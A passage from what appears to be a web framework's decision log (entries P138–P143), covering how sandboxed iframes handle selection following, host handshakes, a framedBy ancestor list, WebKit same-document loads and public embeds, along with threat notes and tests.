  change), and it reaches the page as a draft; the composer is none of those until the person keeps
  it.
- *`selected` re-sent at every frame*: it carries the anchor and its words, which the bridge's rate
  is for, and an older host would open its composer again at each one.
- *`tracked` with `selection: true` and no `id`*: `tracked`'s `id` is a string hosts read, and an
  older host would count each as a malformed report against the page.
- *`inView` computed by the host alone*: the shell can say more (a box its page clips), and the
  host's test still bounds it.

**Tested.** `test/annotate.test.ts` "the followed selection (P138)": `parseReport` rebuilds it from
known fields (an anchor, a label or an id a page adds are dropped), drops a malformed or incomplete
one; `inViewport` and `followsSelection`; through `createHost`, the wire message, an older shell's
reading of it, reports taken only while followed, a show leaving it, a mark's id, `null` and `clear`
ending it, the clamp and `inView`, 60 a second, and the following kept for a new frame; the shell's
runtime: only `selection === true` follows it, a mark's id wins, its tells carry no words and it
calls no focus, selection or listener, the kept `cloneRange`, every `selected` kept, the highlight in
the aria-hidden outlines. `leak/annotate.spec.ts` "a followed selection's place comes as it moves…"
(three engines): a picked element followed and lit, out of view and back as the document scrolls,
orphaned when the page takes it out and found again when it puts it back, a page's own word taken
neither unasked nor after `track(null)` nor past 60 a second, the highlight gone with the following;
"following the selection moves no focus…": with the page's field focused, nothing moves the focus,
the page hears every key, Escape is `cancelled` as before, and the words stay followed after the
host's `clearSelection`, where the layout moves them. `leak/react.spec.ts` "trackedSelection follows
the picked element…": in `trackedAnnotation`'s place, and false gives the mark back;
`test/react-ssr.test.ts` its type. Negative control `track-selection-checks` (taken unasked, at any
rate).

*After Tenny's review (porthole#116), two changes, decided by the reviewer:*

- **No gap at pick time.** A pick's outline went with the pick, and the follow's highlight came only
  once the host's `track` arrived: a frame or two with nothing drawn. Now the element just picked (a
  click's, or a held block's) keeps an outline after `selected`, drawn as the follow's highlight is,
  until the host follows it (the follow takes it over in the same draw, so nothing changes on
  screen) or the pick ends as a selection does: the next pick, or a selection reported after it;
  the host's `clearSelection`; a mode started or stopped (`start`, `stop`); `clear`; Escape in the
  frame (the key is left as it was: nothing prevents or stops it); or the element leaving the page.
  There is no timer. Not `unselected`: a selection made after the pick already ended it as it was
  reported, so the only selection `unselected` can be about is one from before the pick, which the
  pick's own click takes away where text is selected too, and ending on it would take the outline
  away a moment after the pick. An older host never follows, so its people now see the picked
  element outlined until one of those, where before the outline went at once: the shell's change
  alone, bounded by the events that end a selection today.
  So the follow comes before a mode change that a host makes in the same moment (it ends picking
  as its composer opens), the React binding sends the following before the mode (the mode's effect
  now runs after the following's); a host on the core calls `track({ selection: true })` before
  `start` or `stop`. The other way round, the stop ends the outline and the follow draws it again a
  task later, which is the gap this removes.
- **No re-sent `selected` while followed.** While the selection is followed, a scroll sets no
  follow-up for it (P105's re-send once a scroll settles): the follow's reports already say where it
  is, and the re-send spent the bridge's 120 reports a minute, which the person's clicks need. A new
  selection is still reported, as ever. Once the following ends, a scroll re-sends it as before (its
  box is compared with the one last told, so one that moved meanwhile is told then).

*Tested.* `test/annotate.test.ts` "a pick keeps its outline until the host follows it…", "without a
follow, a pick's outline ends as a selection does…", "while the selection is followed, a scroll
re-sends no selected…" (the shell's runtime, as its other tests read it), and the highlight test
reads the outline drawn for either. `leak/annotate.spec.ts` "a pick keeps its outline until the host
follows it, and without a follow it ends as a selection does…" (three engines: outlined after the
pick and 1.5 s on, then gone at Escape, which the page still hears, at a mode started, at stop, at
`clearSelection`, at the next pick, at a selection after a pick, at `clear`; lit as the follow takes
over and gone at its end); "while the selection is followed a scroll re-sends no selected…" (no
`selected` past the settle and the follow-ups' clock while `selectionTracked` comes, then a re-send
once the following ends); the follow's test now finds the picked element outlined before the host
follows it. No new negative control: neither is a defense.

**Revisit when** a host needs two things followed at once (a composer beside an open card); the
selection inside a page's own scrolling box (its `inView` there is the viewport's, not the box's);
Escape in the frame should end a composer by itself; `inView` on a followed mark's `tracked` too; or
an older host's people are seen confused by a pick's outline that stays.


## P139 · 2026-11-08 · On a tab the shell asks no host, and says how its handshake ended · Accepted

Amends P085 (the handshake's give-up) and P099 (a page on a tab). From Raft's publish check (task
#proj-workspace:#232): its Worker opens each version's ticket top-level in a headless browser and
waits a fixed 10.5 s before it shoots, for the shell to give up.

**Context.** The shell asks its host `ui/initialize` up to 40 times, 250 ms apart, before the
runtime is told there is nothing to offer (`runtimeOffer(null)`), since a host may start listening
after the frame's shell runs. It did that on a tab of its own too (`window.top === window`), where
its parent is the window itself: `post` sends nothing there (`window.parent !== window` is false),
so 40 requests sat unanswered in `pending` and the handshake ended 10 s after the page started,
every time. `porthole.use` was null at once on a tab already (P085: it checks the window itself),
so a page drew the same either way; but a tool that shoots a page on a tab can't know when the
shell has settled, and waited for the worst case.

**Decision.**
1. **On a tab the shell asks nothing.** `HANDSHAKE` (`shell/runtime.ts`, spliced into the runtime
   as `HELD_BACK` is) is the handshake as it was, with one first step: given `window.top === window`
   (read as the shell starts, before any content runs; `top` is unforgeable), it ends at once with
   no host (`runtimeOffer(null)`), no request and no timer. In a frame it is as before, unchanged:
   40 tries, 250 ms apart, the first answer taken once, a refusal no answer, and an answer after
   the give-up still taken.
2. **The shell says how its handshake ended**, on the document's root element (`<html>`):
   `data-porthole-host="none"` once no host will
   answer (on a tab, as the shell starts, so before the page's own scripts run; in a frame after
   the 40th try), `"answered"` once one has (a late answer after `"none"` changes it). A tool that
   shoots a page on a tab waits for it instead of a fixed time, and a shell without it (before this
   version) is told apart by its absence: such a tool keeps its fixed wait as the fallback and as
   the most it waits. The attribute is set through `setAttribute` kept before content runs, on the
   root as the shell starts. A whole document (an artifact page) replaces the shell's body once the
   shell's document has loaded, the shell's own script with it, but keeps the root: the render adds
   the page's own `<html>` attributes to it and removes none (a page whose `<html>` carries
   `data-porthole-host` itself says its own word, as it can from a script).

**Not a loosening.** No CSP, sandbox flag, egress, gate or allowlist changes, and no message
changes:
- *Egress.* On a tab the shell sent nothing before either: `post` goes nowhere when the parent is
  the window itself. Now it builds no request either. In a frame every message is as it was.
- *The runtime.* On a tab `porthole.use` was null at once already, and every capability with it;
  `runtimeOffer(null)` now comes at the start instead of 10 s in, which wakes nothing on a tab
  (`use` never waits there). The host functions a page reaches are the bridge's, which a tab has
  none of: nothing was offered there, and nothing is.
- *The attribute.* It is the page's own word and decides nothing: the shell reads it nowhere, and
  no host or gate trusts it. A page can set, change or remove it, as it can any element's
  attribute; all that changes is when a tool that reads it shoots the page, which the page could
  already decide by when it draws. It says nothing the page couldn't learn already (`window.top`,
  and in a frame the host's answer, which the page shares the shell's realm to hear, P053).
- *A frame that claims to be a tab* can't: `window.top` is the browser's own (unforgeable), and a
  frame that reads itself as a tab is one.

**Rejected.**
- *An event (`porthole:standalone`)*: a tool that attaches after it fired misses it; an attribute
  can be read at any time, and its absence says "an older shell" at once.
- *On the shell's own script element*, where it says which locks didn't take
  (`data-porthole-unfixed`), as this entry first had it: a whole document's render replaces the
  body, and the script in it, once the shell's document has loaded, so the word was gone by the
  time a tool reads a page that has loaded (porthole#118's CI: a probe that read it at
  `DOMContentLoaded` read nothing, at the event the shell fires again after the page's scripts).
  The root is the page's too, and frameworks change its attributes, but none removes another's.
- *Shortening the frame's retries too*: a host that mounts the frame before it listens is the reason
  for them, and no tool waits on a frame's handshake.

**Tested.** `test/shell.test.ts` "the shell's handshake with its host (P085, P139)": `HANDSHAKE` run
with its effects recorded and its timers by hand: on a tab, nothing asked, no timer, no host at
once; in a frame, 40 asks 250 ms apart then no host; the first answer once and no more asks; a
refusal no answer, and an answer after the give-up taken; the runtime splices it, gives it
`window.top === window`, asks `ui/initialize` in one place and marks the root (with the setAttribute
kept before the locks; the render removes no root attribute). `leak/served/tab.spec.ts` "the shell
fixes each of its walls in place…": in a frame nothing until the test answers the shell's
`ui/initialize` as a host does (the reference host page answers nothing by itself), then
`"answered"`; `"none"` on a tab once its document is parsed; `leak/served/runtime.spec.ts` "on a
tab, with no host, use resolves null at once, and the shell says so before the page loaded":
`"none"` at the parser's `DOMContentLoaded`, and still after the page's document replaced the
shell's body. No negative
control: it is no defense.

**Revisit when** a tab gets a host of its own (an opener that answers, a web view's native bridge),
which would need it asked; or a tool needs to know more of the shell's state than its handshake
(the page drawn, its scripts run), for which this attribute is no model.


## P140 · 2026-11-09 · A pick stays lit, and a selection kept, only for a host that follows it (`keepSelection`) · Accepted

Amends P138 (its decision 2 and Tenny's "no gap at pick time"). From Ferryman's audit of 0.14.15.

**Context.** P138 changed what every host's people see, not only a host that follows the selection.
After a pick the shell kept the element outlined until the next pick or selection,
`clearSelection`, `start`, `stop`, `clear`, Escape or the element leaving the page, and kept every
`selected` (the element, or a copy of the range) in memory until the next. A host that never calls
`track({ selection: true })` got that too: on Chromium and Firefox the outline was still there 2 s
after the pick, where 0.14.14 took it away with the pick. The outline is in the layer's closed
shadow root and takes no pointer, so the page could neither read it nor be clicked through it; but
it is a change to the default path that a host didn't ask for, which CHANGELOG, ADOPTING and P138
named and THREAT_MODEL §7 didn't. Two smaller findings with it: a host that follows no selection
parsed a page's `selectionTracked` before dropping it, so a malformed one became an
`annotate:invalid` refusal where 0.14.14 ignored the method unread; and ADOPTING said in one
place that a pick's outline goes with it and later that it stays.

The outline and the kept selection exist for one thing: a follow that comes after `selected`
(the host opens its composer on the report, then asks). The shell can't tell at pick time whether
that follow will come, and the host can: it knows whether it follows selections at all.

**Decision.**

1. **`start` says whether the host follows what is selected:** `annotations.start({ ...,
   keepSelection: true })`, on the wire `porthole/annotate.start` with `keepSelection: true` (absent
   when false; `annotateMode` throws for a value that isn't a boolean). It holds until the next
   `start`, and is kept with the mode for a frame that runs later and past a pick that leaves text
   selection on. A `stop` leaves it, so a stop sent as a composer opens doesn't take the selection
   away before the follow arrives.
2. **The shell keeps a selection only while the host follows the selection, or said at its last
   `start` that it will.** Otherwise a `selected` keeps nothing (P138's `held` stays null), a pick's
   outline goes with the pick (`picked` is set only under `keepSelection`), and the end of a
   following lets the kept selection go. That is 0.14.14's behaviour, exactly: the same draw at the
   pick, nothing in memory after it. Under `keepSelection` everything is as P138 has it: the
   outline until the follow takes it over or the pick ends as a selection does, the selection kept
   for a follow asked after `selected`.
3. **A follow asked before the pick needs no option.** While the host follows the selection, each
   `selected` is kept and followed from the next frame, as P138 has it; the highlight is drawn at
   the pick, in the same draw, so there is no gap either.
4. **React** starts the mode with `keepSelection` while `trackedSelection` is given (true or false),
   from the first render: `trackedSelection={composerOpen}` is the shape it documents. Read at each
   start, never a reason for one (after Ferryman's review, below). A host that
   gives `annotating` a `keepSelection` of its own keeps it too.
5. **`createHost` drops `selectionTracked` unread while it follows no selection**, before parsing
   it: no report, no refusal, as 0.14.14 dropped a method it didn't know. While it follows, a
   malformed one is refused as before.

**Versions.** A newer host with a 0.14.15 shell: the shell ignores `keepSelection` and keeps every
pick lit, as it does now. A newer host with an older shell: nothing changes (no follow there). A
0.14.15 host that follows the selection after `selected`, with a newer shell: it never says
`keepSelection`, so the shell has nothing to follow and answers `orphaned`. The composer stays
where `selected` put it, as with an older shell, until the host upgrades (or asks for the follow
before the pick). 0.14.15 is a day old; the CHANGELOG says to upgrade the host with the content
server.

**Not a loosening.** It narrows P138: less is drawn and less is kept for a host that doesn't follow,
and a page's word is read by fewer hosts. No CSP, sandbox, egress or gate change. The page reads
`keepSelection` (it shares the shell's realm, P053), so it learns at every `start` that the host
will follow the selection: before any pick, and earlier than the first `track` would tell it. That
is a property of the host's UI, not of anything the person did or wrote. What the shell keeps (a
reference to the picked element, a copy of the range) is in the shell's script's memory, not in
its layer: only the outline is in the closed shadow root. Negative control `track-selection-checks` now also takes out the unread drop,
with the rate.

**Rejected.**
- *Tying it to the following alone* (keep and outline only while `track({ selection: true })` is
  on, and no option): the host's documented order, P138's sample and React's `trackedSelection`
  ask for the follow after `selected`, which would then always find nothing. Every following host
  would have to follow from before the pick, and get `orphaned` reports while nothing is picked:
  a change to how 0.14.15's hosts call it, where `keepSelection` is one field at `start`. Point 3
  keeps that order working for a host that prefers it.
- *A timer* (keep the pick for a second): P138 chose no timer, and the auditor's 2 s measure would
  still see it.
- *The anchor sent back with `track`, found again by the shell*: no state in the frame, but the
  gap at pick time returns, and a found anchor can be another element than the one picked.
- *`keepPick`* (the auditor's name): what is kept is the words selected too.

**Tested.** `test/annotate.test.ts`: `annotateMode` with `keepSelection` (only where true, a
non-boolean throws); through `createHost`, `start` sends it only where asked and keeps it for a
later frame past a pick; "not following the selection, a selectionTracked is dropped unread…": five
malformed reports and a good one, no refusal and no report, again after a following ended, and a
refusal for the same malformed one while followed; in the shell's runtime, kept only while
followed or kept (`keeps()`), `start` setting it and letting go, `holdSelected` keeping nothing
otherwise, the outline set only under it, a following's end letting go, `stop` leaving it.
`leak/annotate.spec.ts` "without keepSelection or a follow, a pick's outline goes with the pick and
nothing is kept…" (Chromium and Firefox here): no outline at the pick and 2 s on; a page's
malformed `selectionTracked` no refusal; a follow asked after the pick `orphaned`, nothing drawn; a
follow asked before the pick attached and lit, and let go with its end; words selected without it
`orphaned` too. P138's browser tests now start with `keepSelection` where they follow after
`selected` (the outline, the follow, the scroll, the focus), and React's `trackedSelection` test
gives it false from the first render.

*After Ferryman's review of porthole#119, one change and one correction:*

- **React restarts no mode for `trackedSelection`.** Decision 4 first put "`trackedSelection` is
  given" into the mode's key, so the prop appearing or going restarted the mode: a host that keeps
  `annotating` on and gives `trackedSelection` as its composer opens (0.14.15's prop docs allow it)
  sent `start` again, element picking came back on after the pick had ended it, and the person's
  next click in the frame picked again and sent another `selected`. Now the key is the mode alone
  (`elements`, `text`, and the host's own `keepSelection`), and whether `trackedSelection` is given
  is read at each start: it rides with the next one, and is never a reason for one. So it counts
  from the mode's start: given (false is enough) when the mode started, the pick is kept and a
  follow after it is `attached`; given only after the pick, nothing was kept and the follow is
  `orphaned`, which is decision 2 for a host that hadn't said it follows (0.14.15 was `attached`
  there because it kept every host's pick). No shell change, and no message between starts: the
  shell needs the word before the pick, and a start is where React has it, given from the first
  render as documented.
- **Where things are.** Only the outline is in the layer's closed shadow root; the kept selection
  (a reference to the element, a copy of the range) is in the shell's script's memory, and it is
  the page's own DOM. `keepSelection` tells the page at every `start` that the host will follow the
  selection, before any pick and earlier than the first `track`. THREAT_MODEL §7 now says both.

*Tested.* `leak/react.spec.ts` "trackedSelection given or left out while annotating stays on
restarts no mode…" (Chromium and Firefox here): with the mode left on, `trackedSelection` given after
the pick restarts nothing (the next click is no second `selected`) and the follow is `orphaned`, and
taking it away restarts nothing either; given as false from the first render, the follow after the
pick is `attached` and the next click again no second `selected`. With "is given" back in the key,
it fails at the second pick.

**Revisit when** a host needs the pick kept without following it (a host that draws its own
highlight from `selected`), or a host is seen confused by `orphaned` after an upgrade.


## P141 · 2026-11-09 · An app framed by another: its outer page may be an ancestor of its frames, never their host (`framedBy`) · Accepted; amended by P144

From Raft (task #botiverse-raft-deployment:#245, Tenny): Deck (`https://deck.raft.build`, and
`https://deck-aws-dev.raft.build` on staging) frames the Raft app (`app.raft.build`) in an iframe.

**Context.** `frame-ancestors` is checked against every ancestor, not only the parent: a frame the
app shows inside Deck has Deck above the app, and every policy Porthole sends names the host
origins alone (`appOrigins`, `hostOrigins`), so each of the app's frames went blank inside Deck.
The same list is also who a frame hears and tells: the shell's and the nested shell's message
origins, the pages' and doors' `data-porthole-hosts`, the host kit's checks for redirect entry and
the handoff. Adding Deck to `appOrigins` would let it frame content *and* speak to it as its host:
answer a shell's `ui/initialize`, call host functions on the bridge's word, hear what a frame says
to its host. The app frames content; Deck frames the app. Only the first is a host.

**Decision.**

1. **`framedBy: readonly string[]`**, on `createServer` and `createContentHost` (and on the helpers
   a content Worker of its own answers with: `statusPage`, `doorResponse`, `doorStatusResponse`
   and `nestedShellResponse` take it too), names origins that may be an **ancestor** of every
   frame Porthole serves, above a host origin's page. Default none: every response is as before,
   byte for byte.
2. **They are in every `frame-ancestors` and nowhere else**: after the host origins, in each
   policy `/server` sends (a shell, an artifact page, a file set's pages and files and their own
   frames, a nested page's shell, page and files, the MCP Apps proxy, a door and a door that doesn't
   open, the status, entry and tab-only pages, assets, a renewal, a url-mode app's answers: one
   list in `createServer`, `frameAncestors`) and in
   the host kit's authorize route's pages. Never a message origin of a shell, a nested shell, a
   door or a page; never in `data-porthole-hosts` or a shell's plan; never a host origin for
   `entry.authorizeUrl`, the handoff's `Origin` check (still `appOrigins` alone) or the content
   domain's clash rules, which they are checked against apart.
3. **They are checked as host origins are, more narrowly**: exact origins, `https://host[:port]`
   (`http://` on loopback alone, for development), lowercase, no path, no wildcard, no keyword, never
   `"null"` or a desktop scheme (an outer page is a web page); none a host origin (one origin is a
   host or an outer page, never both); none on, or maybe the same site as, the content domain.
   A bad one throws (`framedBy: …`), as a bad host origin does, before anything goes into a header;
   the host kit's fallback makes it a lasting `misconfigured`, as it does a bad app origin.
4. **The direct parent must still be a host origin, and Porthole holds it so where it can.**
   `frame-ancestors` can't say "an ancestor but not the parent": with `framedBy`, an outer page
   that frames content directly is let in by the browser. Such a frame gets no host:
   - *Heard:* the shell, the nested shell and a door take a message only from a host origin
     (`event.origin` in its plan's `origins`): the outer page's `ui/initialize` answer is dropped,
     the handshake ends with no host (`data-porthole-host="none"`, P139), `porthole.use` is null,
     and the bridge never runs: no host function is called on its word.
   - *Told:* Porthole's own words go to each web host origin by name, so only a host origin as the
     parent receives them. The one exception was the `*` fallback where a desktop scheme is a host
     origin (P070, its item 6), whose premise ("these pages are framable only by the host origins,
     so their parent is one") `framedBy` breaks. Now, where a page's `frame-ancestors` names anyone
     beyond its host origins (`data-porthole-strict-parent` on the status, entry and door pages;
     `strictParent` in a nested shell's plan), `*` goes only to a parent the engine names
     (`location.ancestorOrigins[0]`, not masked as `"null"`) as one of the host origins: an outer
     page as the parent, or a parent the engine doesn't name, is never told. Without `framedBy`
     the rule is P070's, unchanged.

**What it re-opens (PRINCIPLE 1).** An outer page may now be an ancestor of content, which no
origin but the host's could be.
- *Clickjacking and framing the app's content from another app*: bounded to the origins the host
  names, each exact; the host's own page between them stays the host's (its `frame-ancestors` is
  the app's to set: Raft's in Terraform, not Porthole's).
- *An outer page framing content directly*: it needs an address to frame. Tickets come from the
  host's issue endpoint and are used once; a clean address in a frame is the tab-only page (P125);
  a sealed address is in the frame's own document. If it has one, the frame loads, but as above it
  is no host. It hears what content says to its parent with `*` itself: the content shell's own
  notices (its runtime posts to `*`, P053: the content shares that realm and could post anything
  itself), annotation and find reports. That is the content's word, which any parent of a frame
  could always hear, and which the outer page must treat as untrusted; on a nested page the shell
  passes the page's words to host origins alone, by name, so an outer parent hears none of them.
- *Partitioned cookies*: a frame below the outer page is keyed to the top-level site, the outer
  page's (CHIPS), as any embedding is. Where the outer page is another site than the app, a
  session made inside it is that partition's alone; where it is the same site (Deck at
  `deck.raft.build`, the app at `app.raft.build`: both `raft.build`), it is the partition the app's
  own tab uses too, as for any page of that site. No sharing is added across sites.

**Rejected.**
- *Adding the outer page to `appOrigins`*: it would be a host: heard, told, an origin for entry
  and the handoff. Exactly what Tenny ruled out.
- *A wildcard, or any https origin*: an outer page is one product's, named.
- *Refusing an outer page as the parent outright*: no header can, and a shell that refused to draw
  where `ancestorOrigins[0]` is an outer page would decide nothing on Firefox's masked `"null"`
  (measured: Firefox masks a `no-referrer` frame's ancestors, Chromium names them), while it is no
  host already.
- *The outer origins in the pages' bodies, for the `*` check*: one boolean (`strict`) says enough
  (the parent must be named, and a host origin), and keeps them out of everything but the header.

**Tested.** `test/framed-by.test.ts`: `framedBy` taken (https, loopback http) and refused (a
wildcard, a path, uppercase, `*`, `'self'`, a list, a CSP injection, `"null"`, a desktop scheme,
plain http, a host origin, the content domain and its site), in `createServer`, the helpers and
the host kit; **the bound**: every answer of 23 (a shell and its used ticket, a 404, a door and a
used door, an artifact page, the MCP Apps proxy, two file sets' tickets, pages, scripts, files and
refused renewals, one of them with its own frames, a nested page's shell, page, script and ended
access, a url-mode app's entry page and answer), under host origins with a desktop scheme and one
`framedBy`, names it in `frame-ancestors` after the host origins, every
framed document has `frame-ancestors`, and none says the outer origin in another header or its body
(not in `data-porthole-hosts`, not in a plan's `origins`); without `framedBy` none is strict and
none names it; the helpers' defaults are as before; the host kit's content and authorize route's pages name it,
and the handoff refuses its `Origin` (403) where the app's own is taken. Assets and the tab-only
page take the same one list (`frameAncestors`), untested apart. **The negative controls**: the status script, strict, says `*` only
to a parent named as a host origin (desktop: yes; the outer page, `"null"`, unnamed: no), and not
strict says it as before; the nested shell's script, given `framedBy`, says no `*` to an outer
parent and passes none of its words to the page, while a host's word passes. Taking the strict
condition out fails both. `leak/served/framed-by.spec.ts` (Chromium and Firefox here; WebKit not
run on this machine): below the outer page, the app's frame shows and is answered by the app; below
a foreign page it is refused; the outer page framing content itself sees the frame load and its
`ui/initialize` answer refused, the handshake ending `"none"`; a door framed by the app tells it
`open`, framed by the outer page says nothing to it (with the strict condition taken out it says
`*`, and the probe fails). No weakening in `leak/weakenings.ts`: the probes above are the
control, run as mutations.

**Revisit when** an outer page needs to speak to a frame (then it is a host, and needs
`appOrigins`), browsers give a policy for the parent alone, or a host wants an outer page to frame
content without its own page between them.

## P142 · 2026-11-09 · A set's pages without the Navigation API, and a page that stays at a link within it · Accepted

From Raft (task #proj-workspace:#251, InNOut): on staging, in a multi-page served artifact, WebKit
18.2 (Playwright 1.49.1, Safari 18's engine, no Navigation API) started the display again at its
entry on every link to another page of the set, and on a link to `#bottom` in the same page. Then
on WebKit 26.6 (Playwright 1.63, with the API): pages fine, `#bottom` started it again about 2.5 s
after the click. Chromium: both fine. Amends P084 and P098 (its "Revisit when": an engine without
the Navigation API).

**Measured** (the leak harness; WebKit r2104 = 18.2 run with Playwright 1.49.1 and Ubuntu 24.04's
libraries, WebKit 26.6, Chromium and Firefox 155 with Playwright 1.63; "without the API" is the
frame with `navigation` and every `Navigat*` interface deleted before the shell runs, and WebKit
18.2 itself):
- *A link to another page, without the API.* The shell said nothing. The leaving page's notice
  comes from the guard's `navigate` listener (P084), and the arriving page's `arrived: true` was
  set inside the guard's own block (P098, so `navigate-guard` would take it out). Neither exists
  without the API. The frame's click handler still opens the page (`location.assign`). The new
  page's load reached `pagesOfSet` with no notice, and its `ui/initialize` ended the wait at once
  ("a hello before any notice"): started again at once (failed on Chromium without the API and on
  WebKit 18.2).
- *A link to `#bottom`.* Not a navigate event the shell announces: the guard passes a
  same-document navigation without a word, and the frame's click handler leaves a `#` link to the
  browser. Not the shell treating `hashchange` as navigation: nothing listened for it. It is a
  `load`. **WebKit fires the `<iframe>` element's `load` for the first navigation within the
  frame's document**: a listener on the host page's iframe saw it, no request reached the server,
  and the document stayed (its globals, its scroll, `location.hash`). On 18.2 the load comes before
  the frame's `popstate` and `hashchange`; on 26.6 after them. Chromium and Firefox fire none. The
  web platform takes any load after the first as the content navigating away (P031), and
  `pagesOfSet` waited `LATE_NOTICE_MS` (2 s) for a notice. None came, so the display started
  again: the 2.5 s InNOut saw. With the API or without it.

**Decision.**
1. **A set's page that a navigation opened says `arrived: true` as it starts, with or without the
   Navigation API.** `arrived` is set outside the guard's block, from the plan alone (files, and
   no ticket's address). Without the API it is the page's only word, and P098 already takes it on
   either side of the load. No click fallback for the leaving notice: P098 takes the arriving
   page's word without one, and a click handler would cover links only, not `location`. So
   `arrived` alone covers it, and the tests show it does. `navigate-guard` (P079's control) also
   takes `arrived` out, so it still takes out every notice of a set's pages.
2. **A navigation within a page's document says the page stayed**: `porthole/navigating
   { url, same: true, set }` on each `popstate` and `hashchange` (window listeners the shell adds
   before content runs), in a set's page (files and their version), with or without the API. It is
   never a page change. `pagesOfSet` takes it for the load it came after, or for the next one within
   `LATE_NOTICE_MS` only (not P084's ten seconds: it is no page to come). It never shortens a
   page's notice already given, and is taken however often the same address comes again. Like
   `arrived`, it must name the mounted version: another version's, or none, ends a wait at once,
   started again. The shell adapter forgets nothing for it (the page's watches and subscriptions go
   on). A display whose pages never come with files is as before: every load after the first starts
   it again at once.

**What stays the accepted limit** (P079, P099, unchanged). Without the Navigation API the guard
gets no events. A served frame can navigate itself to another content origin (`frame-src` lets it
in), and a page on a tab can navigate itself away, or to a `blob:` document of its own. Every
other navigation without the API is as before. Another path of its origin, a file that isn't a
page, an outside site (`frame-src` stops it): the display starts again (or, on Firefox, an outside
site leaves the document as it was). A link to a page the version doesn't have is one of these:
the content service's 404 carries no shell, so no notice comes, and the 404 shows until
`LATE_NOTICE_MS` runs out, then the display starts again at the entry (measured on WebKit 18.2,
0.14.18: about 2.4 seconds). A single-document served artifact (no files, so no version in
its notices), and every display that isn't an artifact with files, still starts again at a load
after the first. On WebKit that includes the first link within the page. A frame can't tell the host
a load is no new document without a version to name, and none of those waits for a notice
(P031).

**Threat (PRINCIPLE 1): nothing loosened.** No CSP, sandbox, guard rule, gate or origin changed;
the guard stops what it stopped, where it has events. The host takes a notice as before: only for
a display whose pages may come with files, from the frame's window and origin, naming the mounted
version, within its window. Both notices are the content's word. Content could always send
`porthole/navigating` itself (P084: it only spares a restart, which P031 says is no wall).
`arrived` without the API, or `same` from a listener, gives it nothing it lacked. A `same`
notice's grant is shorter than the one content could already ask for. The wall against a
navigated document running is the embedding page's `frame-src`, as P031 has it.

**Tested.** `leak/served/files.spec.ts`:
- with the API: a link down the entry page and down a page a link opened. The page scrolls, the
  document stays, the display goes on, the frame announces no page change (only `same`), and the
  host blocks nothing.
- without the API: a link to another page and back (one outcome, nothing blocked), and the link
  down the page as above.
- the negative controls: a file that isn't a page and another path of the origin still start the
  display again at its entry, and an outside site hears nothing.

All pass on Chromium, WebKit 26.6 and Firefox 155, and on WebKit 18.2 itself. Before the fix, the
page link failed on Chromium without the API and on WebKit 18.2, and the link down the page failed
on WebKit 18.2 and 26.6 (started again). `test/pages-of-set.test.ts`: `same` before or after its
load; again at the same address; no grant past `LATE_NOTICE_MS`; a page's grant kept; another
version, or none, ends the wait; nothing for displays without files. `test/runtime-review.test.ts`:
a `same` notice ends no watch (it failed before). Controls: `same-document-notice` (the listeners
out) fails both link-down cases on all three engines (the frame says nothing; on WebKit the display
starts again too). `navigate-guard` now also fails the page link without the API and both link-down
cases, whose second page is opened by a link.

**Revisit when** an engine stops firing a frame's load for a navigation within its document
(the `same` notice then has no load to explain), single-document served artifacts need it (give
their notices the version), or hosts need Safari before 26 on a tab (P099's limit stands).

## P143 · 2026-11-10 · An embedded document: a public grant with no host, framed by any page (`embed`) · Accepted; amended by P145

From Raft (Tenny): public artifacts embedded on any site, as a video is. The host's own outer page
(its code, no author code, and no host: it hears and tells nothing) frames the content frame, and
any site frames that page.

**Context.** `frame-ancestors` names every ancestor (P141), so a frame below an unknown site needs
`*`: "the outer page only" can't be said. P141 rejected a wildcard for `framedBy` because an outer
page there is one product's and sits above a host, whose frames carry a viewer, a level and host
functions. Here no host exists, and the page is public: it has no viewer to take anything from.
The risk is the other way: a bug that lets `*` reach a reader's session makes signed-in content
frameable anywhere. So `*` hangs on a flag the host mints on purpose, signed, and every other
session is held to be unchanged.

**Decision.**

1. **`Grant.embed: true`**, taken only where the server opted in (`createServer({ embeds: true })`,
   `createContentHost({ embeds: true })`; default off, two switches), only with `anonymous: true`
   and no `level` or `user`, and only for an **artifact's page that isn't nested**: never a url-mode
   app, a served shell or the sandbox proxy (each needs a host to send it content or to relay; the
   proxy speaks to its parent itself), never a nested display. Anything else throws at `issue`, as
   does `embed` that isn't `true`; `enterBy` (a clean address is a tab's, P125) and `doorAnswer`
   refuse it too. `embeds` that isn't a boolean throws at `createServer`.
2. **Signed into the session.** The session carries `m: 1` (not `e`: a sealed address's `e` is its
   session's end, and a redirect entry's state is marked `e`), and so does the frame's sealed files'
   address (P083), so it is never added to a session or taken from one without breaking the MAC or
   the seal. The ticket's record carries `embed`. An embed session's cookie has a name of its own,
   `__Host-porthole-e-<key>`, read only with `m: 1` (and the instance's own name only without it):
   where a browser partitions no cookies and holds both for one instance, the other session is the
   one served, never replaced or changed by the embed's. With `embeds` off, an embed ticket, cookie
   or sealed address opens nothing (it is refused, not read as another session): turning it off is
   a kill switch.
3. **Any ancestor, for that session only.** Every answer of an embed session says `frame-ancestors
   *` instead of the server's list: its document (a ticket's, a cookie's reload), a file set's
   pages and files (its own frames: `*` already covers its origin), assets, renewals, and its status
   pages: the host's refusal, a version gone, a missing page, and its ended access (a sealed address
   this server sealed with `m`, once it no longer opens). Without `embed`, every answer is as
   before, byte for byte. Answers before any session exists (a used ticket, a request with no
   cookie) can't know of one and are as before.
4. **No host at all.** The plan's `origins` are `[]`; a status page's `data-porthole-hosts="[]"`
   (and so `data-porthole-strict-parent`, P141). The shell reads its plan's hosts first
   (`hostless`): it asks no host and ends its handshake at once, as on a tab (P139: `HANDSHAKE` is
   given "no host"), `data-porthole-host="none"`, no `ui/initialize`, no timer, `porthole.use`
   null; and it says nothing to any parent: its one `post` (requests, answers, its own `*`
   notices of P053: sizes, errors, navigation, storage) and the annotation and find runtimes'
   reports are held. No origin is in an empty list, so it hears no one. `issue` answers
   `reports: false` and no viewer.
5. **No door** is minted: a door tells a host how loading went, and there is none.
6. **`authorize.check` is told `embed: true`** for an embed session (absent for every other), and
   its cached answers are an embed session's own: a host holds its embed subject to embed sessions.
7. **`statusPage` and `doorStatusResponse` take `embed: true`** (then no `hostOrigins`,
   `framedBy` or `frameAncestors`): `*`, told to no one, for a content Worker's own answer before an
   embed session exists (not public, rate-limited), shown where the embed is.

**What it re-opens (PRINCIPLE 1).** Any site may frame an embed session's documents.
- *Clickjacking*: with nothing to click. The session has no viewer and no level; there is no host,
  so no capability, no runtime host function, no `comments`, `copyText` or `openLink`, and the
  bridge never runs. A link out of the page goes nowhere (the guard stops it, P079; the frame's
  sandbox has no popups and no top navigation): the host's outer page is the way out.
